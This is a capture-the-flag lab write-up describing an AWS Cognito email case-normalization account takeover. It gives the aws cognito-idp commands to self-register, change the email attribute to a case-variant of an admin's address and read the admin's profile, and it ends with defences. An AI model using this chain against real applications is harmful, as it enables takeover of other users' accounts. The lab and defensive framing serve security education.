# Incognito Travel (Easy) - AWS Cognito email-normalization account takeover

**HackSmarter lab:** https://www.hacksmarter.org/courses/10115bdd-ca15-49c4-b34c-670645fc55ab/take

> **Chain:** the SPA ships its Cognito config to the browser -> self-register a throwaway user -> use the authenticated `UpdateUserAttributes` call to change your email to a CASE-VARIANT of the admin's address -> the app treats the two as the same identity on one code path but not another (normalization mismatch) -> log in and read the admin's `/profile`, which returns the flag.
> No VM/VPN. The flag rotates per deployment and is redacted.

## Recover the Cognito config from client JS
The front end carries the User Pool id, app client id and region in its bundle (Amplify-style config).
Pull them out of the JS and talk to the public `cognito-idp` endpoint directly:
```
# from the bundle: UserPoolId=<pool>, ClientId=<client>, region=<region>
$ aws cognito-idp sign-up --client-id <client> --username agent@<domain> --password '<Pass123!>' --region <region>
$ aws cognito-idp confirm-sign-up ...        # if self-confirm / a code flow is allowed
$ aws cognito-idp initiate-auth --client-id <client> --auth-flow USER_PASSWORD_AUTH \
    --auth-parameters USERNAME=agent@<domain>,PASSWORD='<Pass123!>' --region <region>   # -> access_token
```

## The attack: email case-variant identity confusion
With your own `access_token`, change your email attribute to a case-variant of the admin's address
(e.g. `<Admin>@<domain>` where the real admin is `<admin>@<domain>`):
```
$ aws cognito-idp update-user-attributes --access-token <token> \
    --user-attributes Name=email,Value='<Admin>@<domain>' --region <region>
```
Cognito stores the attribute as given, but the application's profile lookup normalizes/compares the
email case-insensitively. The two addresses collide: you authenticate with YOUR password but resolve
to the ADMIN's record. Log in and read the admin profile:
```
GET /profile   ->   admin data, including the flag  [redacted]
```

## Why it works
An identity is only safe if every layer agrees on what "the same user" means. Here the IdP treats the
email as case-sensitive while the app treats it as case-insensitive. That mismatch lets a changed
attribute on your account shadow another user's identity. The same class covers Unicode/whitespace
normalization and trailing-dot/plus-address variants.

## Defence
- Canonicalize identifiers once, at the trust boundary, and compare the canonical form everywhere
  (store the normalized email; enforce uniqueness on it).
- Never let a user set an email to one that already exists in any case/Unicode form without a verified
  ownership challenge.
- Do not expose self-service attribute changes on a security-relevant field without re-verification.
